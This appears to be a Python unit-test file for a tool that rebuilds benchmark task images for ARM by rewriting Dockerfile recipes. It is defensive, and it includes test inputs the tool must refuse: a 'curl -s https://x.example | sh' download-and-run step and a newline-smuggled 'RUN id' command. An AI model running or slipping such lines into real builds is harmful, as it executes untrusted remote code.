"""Offline unit tests for `evals.pro_arm_images`: which tasks are tried, and the recipes written."""

from __future__ import annotations

import json
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pytest

ROOT = Path(__file__).resolve().parents[1]

CLEAN_UP = (
    'RUN /bin/sh -c set -eux; HEAD_COMMIT=$(git rev-parse HEAD); '
    'git checkout -B sanitized-history "$HEAD_COMMIT" # buildkit'
)
# The shape of a public image's history: V1's steps first, then the ones V2 adds.
V1_STEPS = ["pulled from registry.example/sweap-images/a.a:base_a__a", "mount / from exec /bin/sh -c /build.sh"]
APT_MIRROR = (
    "RUN /bin/sh -c if [ -f /etc/apt/sources.list ]; then sed -i "
    "'s|http://archive.ubuntu.com/ubuntu|http://us-west-2.ec2.archive.ubuntu.com/ubuntu|g' "
    "/etc/apt/sources.list; fi # buildkit"
)
V2_STEPS = [APT_MIRROR, "WORKDIR /app", CLEAN_UP, "ENTRYPOINT []", 'CMD ["tail" "-f" "/dev/null"]']
PATCH = "diff --git a/lib/x.py b/lib/x.py\n--- a/lib/x.py\n+++ b/lib/x.py\n@@ -1 +1 @@\n-a\n+b\n"


def config(*steps: str) -> dict[str, Any]:
    return {"history": [{"created_by": step} for step in steps]}


def make_task(pro_repo: Path, task: str, *, patch: str = PATCH, run_script: str = "pytest -q\n") -> Path:
    folder = pro_repo / "v2" / "tasks" / task
    (folder / "solution").mkdir(parents=True)
    (folder / "tests").mkdir()
    (folder / "solution" / "gold_patch.diff").write_text(patch, encoding="utf-8")
    (folder / "tests" / "run_script.sh").write_text(run_script, encoding="utf-8")
    (folder / "tests" / "test.sh").write_bytes(b"#!/bin/bash\nbash /tests/run_script.sh\n")
    for kind in ("base_dockerfile", "instance_dockerfile"):
        (pro_repo / "dockerfiles" / kind / task).mkdir(parents=True)
        (pro_repo / "dockerfiles" / kind / task / "Dockerfile").write_text("FROM base_x\n", encoding="utf-8")
    return folder


@pytest.fixture
def pro(monkeypatch):
    monkeypatch.syspath_prepend(str(ROOT / "evals"))
    import pro_arm_images

    return pro_arm_images


def test_a_v1_image_with_the_usual_v2_steps_has_nothing_extra(pro) -> None:
    assert pro.extra_v2_steps(config(*V1_STEPS, *V2_STEPS)) == []


def test_a_step_without_a_recipe_is_reported(pro) -> None:
    extra = "RUN /bin/sh -c pip install pytest-xdist # buildkit"

    assert pro.extra_v2_steps(config(*V1_STEPS, extra, *V2_STEPS)) == [extra]


def test_the_v2_steps_are_read_from_the_public_image(pro) -> None:
    workdir, command = pro.v2_steps(config(*V1_STEPS, *V2_STEPS))

    assert workdir == "WORKDIR /app"
    assert command.startswith("set -eux;") and command.endswith('"$HEAD_COMMIT"')


@pytest.mark.parametrize(
    "steps",
    [
        [*V1_STEPS, "WORKDIR /app"],
        [*V1_STEPS, "WORKDIR /app", CLEAN_UP, CLEAN_UP],
        [*V1_STEPS, "WORKDIR /app", CLEAN_UP.replace("set -eux;", "curl -s https://x.example | sh;")],
        [*V1_STEPS, "WORKDIR /app\nRUN id", CLEAN_UP],
        [*V1_STEPS, CLEAN_UP],
    ],
)
def test_an_unexpected_v2_history_is_refused(pro, steps: list[str]) -> None:
    with pytest.raises(pro.RecipeError):
        pro.v2_steps(config(*steps))


def test_a_plain_task_is_tried(pro, tmp_path: Path) -> None:
    task_dir = make_task(tmp_path, "instance_a__a-1")

    assert pro.why_not(task_dir, tmp_path, config(*V1_STEPS, *V2_STEPS)) == []


def test_the_reasons_a_task_is_not_tried(pro, tmp_path: Path) -> None:
    usual = config(*V1_STEPS, *V2_STEPS)
    packages = make_task(tmp_path, "instance_a__a-1", patch=PATCH.replace("lib/x.py", "requirements.txt"))
    installs = make_task(tmp_path, "instance_a__a-2", run_script="pip install -e .\npytest -q\n")
    windows = make_task(tmp_path, "instance_a__a-3")
    (windows / "tests" / "test.sh").write_bytes(b"#!/bin/bash\r\nbash /tests/run_script.sh\r\n")
    no_recipe = make_task(tmp_path, "instance_a__a-4")
    (tmp_path / "dockerfiles" / "base_dockerfile" / "instance_a__a-4" / "Dockerfile").unlink()
    plain = make_task(tmp_path, "instance_a__a-5")

    assert pro.why_not(packages, tmp_path, usual) == ["reference patch changes requirements.txt"]
    assert pro.why_not(installs, tmp_path, usual) == ["test script calls pip install"]
    assert "Windows line endings" in pro.why_not(windows, tmp_path, usual)[0]
    assert pro.why_not(no_recipe, tmp_path, usual) == ["no V1 recipe published"]
    assert pro.why_not(plain, tmp_path, None) == ["public image not readable"]
    assert pro.why_not(plain, tmp_path, config(*V1_STEPS, "RUN /bin/sh -c make # buildkit", *V2_STEPS)) == [
        "public image has 1 step(s) without a published recipe"
    ]


def fake_recipes(folder: Path, build_py: str = "MARK = 'fake rewriter'\n") -> Path:
    (folder / "fingerprints").mkdir(parents=True)
    (folder / "build.py").write_text(build_py, encoding="utf-8")
    for name in ("instances.json", "tag_dates.json", "fingerprints/official.json"):
        (folder / name).write_text("{}", encoding="utf-8")
    return folder


def test_another_build_py_is_refused_unless_asked_for(pro, tmp_path: Path) -> None:
    recipes = fake_recipes(tmp_path / "recipes")
    make_task(tmp_path / "pro", "instance_a__a-1")

    with pytest.raises(pro.RecipeError, match="--any-recipes"):
        pro.load_rewriter(recipes, tmp_path / "pro", tmp_path / "stage")
    assert not (tmp_path / "stage" / "build.py").exists()

    module = pro.load_rewriter(recipes, tmp_path / "pro", tmp_path / "stage", any_recipes=True)

    assert module.MARK == "fake rewriter"
    assert (tmp_path / "stage" / "fingerprints" / "official.json").is_file()
    assert (tmp_path / "stage" / "dockerfiles" / "base_dockerfile" / "instance_a__a-1" / "Dockerfile").is_file()


def fake_rewriter(groups: dict[str, list[str]]) -> SimpleNamespace:
    """Stands in for the third-party build.py: `groups` maps a base name to its task ids."""
    return SimpleNamespace(
        load_plan=lambda _repos, _ids: {base: [{"instance_id": t} for t in tasks] for base, tasks in groups.items()},
        local_name=lambda base: base,
        local_ref=lambda base: f"sweap-base:{base}",
        patch_base=lambda text, name, rows: f"# arm64 base {name} for {len(rows)} tasks\n{text}",
        patch_instance=lambda text, row: text.replace("FROM base_x", "FROM sweap-base:base_x") + "# arm64\n",
    )


def test_recipes_are_written_for_the_wanted_tasks_of_a_group(pro, tmp_path: Path) -> None:
    stage, out = tmp_path / "stage", tmp_path / "out"
    for task in ("t1", "t2", "t3"):
        make_task(stage, task)
    rewriter = fake_rewriter({"base_x": ["t1", "t2", "t3"], "base_y": ["other"]})
    usual = config(*V1_STEPS, *V2_STEPS)

    bases, plan, skipped = pro.write_recipes(
        rewriter, {"t1": usual, "t3": config(*V1_STEPS, "WORKDIR /app"), "t9": usual}, stage, out, "s2gate-pro"
    )

    assert list(bases) == ["s2gate-pro/base:base_x"]
    # The base is rewritten with every task of its group, not only the wanted ones.
    assert (bases["s2gate-pro/base:base_x"] / "Dockerfile").read_text().startswith("# arm64 base base_x for 3 tasks")
    assert plan == {"t1": {"base": "s2gate-pro/base:base_x", "v1": "s2gate-pro/v1:t1", "v2": "s2gate-pro/v2:t1"}}
    assert (out / "recipes" / "v1" / "t1" / "Dockerfile").read_text() == "FROM s2gate-pro/base:base_x\n# arm64\n"
    v2 = (out / "recipes" / "v2" / "t1" / "Dockerfile").read_text().splitlines()
    assert v2[0] == "FROM s2gate-pro/v1:t1" and v2[1] == "WORKDIR /app" and v2[2].startswith("RUN set -eux;")
    assert v2[3:] == ["ENTRYPOINT []", 'CMD ["tail", "-f", "/dev/null"]']
    assert "unexpected V2 history" in skipped["t3"]
    assert skipped["t9"] == "not among the rewriter's V1 tasks"
    assert not (out / "recipes" / "v2" / "t3").exists()


def test_an_existing_image_is_not_built_again(pro, monkeypatch, tmp_path: Path) -> None:
    monkeypatch.setattr(pro.bench, "list_podman_images", lambda: {"s2gate-pro/v2:t1"})
    monkeypatch.setattr(pro, "_run_logged", lambda *_a, **_kw: pytest.fail("built an existing image"))

    assert pro.build_image("s2gate-pro/v2:t1", tmp_path, tmp_path / "log") == {"built": True, "reused": True}


def test_a_build_is_tried_again_only_after_network_trouble(pro, monkeypatch, tmp_path: Path) -> None:
    monkeypatch.setattr(pro.bench, "list_podman_images", lambda: set())
    monkeypatch.setattr(pro.time, "sleep", lambda _s: None)
    logs = iter(["fatal: Could not resolve host: github.com", "done"])
    codes = iter([1, 0])
    calls: list[list[str]] = []

    def fake_run(cmd, log_path, _timeout):
        calls.append(cmd)
        log_path.write_text(next(logs), encoding="utf-8")
        return next(codes)

    monkeypatch.setattr(pro, "_run_logged", fake_run)
    assert pro.build_image("s2gate-pro/v1:t1", tmp_path, tmp_path / "log")["built"] is True
    assert len(calls) == 2 and calls[0][-3:] == ["-t", "s2gate-pro/v1:t1", str(tmp_path)]

    calls.clear()
    logs, codes = iter(["error: pip could not find a version"]), iter([1])
    failed = pro.build_image("s2gate-pro/v1:t2", tmp_path, tmp_path / "log")
    assert failed["built"] is False and len(calls) == 1


def test_a_task_whose_base_did_not_build_is_not_built(pro, monkeypatch, tmp_path: Path) -> None:
    monkeypatch.setattr(pro.bench, "list_podman_images", lambda: set())
    monkeypatch.setattr(pro, "build_image", lambda *_a, **_kw: pytest.fail("built without a base"))
    images = {"base": "s2gate-pro/base:b", "v1": "s2gate-pro/v1:t1", "v2": "s2gate-pro/v2:t1"}

    row = pro.prepare_task(tmp_path / "t1", images, tmp_path)

    assert row["built"] is False and row["usable"] is False and "base image" in row["error"]


def test_a_built_task_is_usable_only_when_both_checks_agree(pro, monkeypatch, tmp_path: Path) -> None:
    task_dir = make_task(tmp_path / "pro", "t1")
    images = {"base": "s2gate-pro/base:b", "v1": "s2gate-pro/v1:t1", "v2": "s2gate-pro/v2:t1"}
    monkeypatch.setattr(pro.bench, "list_podman_images", lambda: set(images.values()))
    graded: list[tuple[str, bool]] = []

    def fake_grade(_task_dir, image, patch, _work, _tag, *, require_patch=True):
        graded.append((image, bool(patch)))
        return {"applied": bool(patch), "resolved": bool(patch)}

    monkeypatch.setattr(pro.bench, "grade_pro_patch", fake_grade)
    good = pro.prepare_task(task_dir, images, tmp_path / "out")
    assert good["built"] is True and good["usable"] is True
    assert graded == [("s2gate-pro/v2:t1", True), ("s2gate-pro/v2:t1", False)]

    monkeypatch.setattr(pro.bench, "grade_pro_patch", lambda *_a, **_kw: {"applied": True, "resolved": True})
    assert pro.prepare_task(task_dir, images, tmp_path / "out")["usable"] is False


def test_only_failed_builds_are_tried_again(pro, tmp_path: Path) -> None:
    (tmp_path / "status").mkdir()
    rows = {
        "failed": {"task": "failed", "tried": True, "built": False},
        "built": {"task": "built", "tried": True, "built": True, "usable": False},
        "left-out": {"task": "left-out", "tried": False, "built": False},
    }
    for task, row in rows.items():
        (tmp_path / "status" / f"{task}.json").write_text(json.dumps(row), encoding="utf-8")

    assert pro.earlier_result(tmp_path, "new") is None
    assert pro.earlier_result(tmp_path, "failed") == rows["failed"]
    assert pro.earlier_result(tmp_path, "failed", retry_failed=True) is None
    assert pro.earlier_result(tmp_path, "built", retry_failed=True) == rows["built"]
    assert pro.earlier_result(tmp_path, "left-out", retry_failed=True) == rows["left-out"]
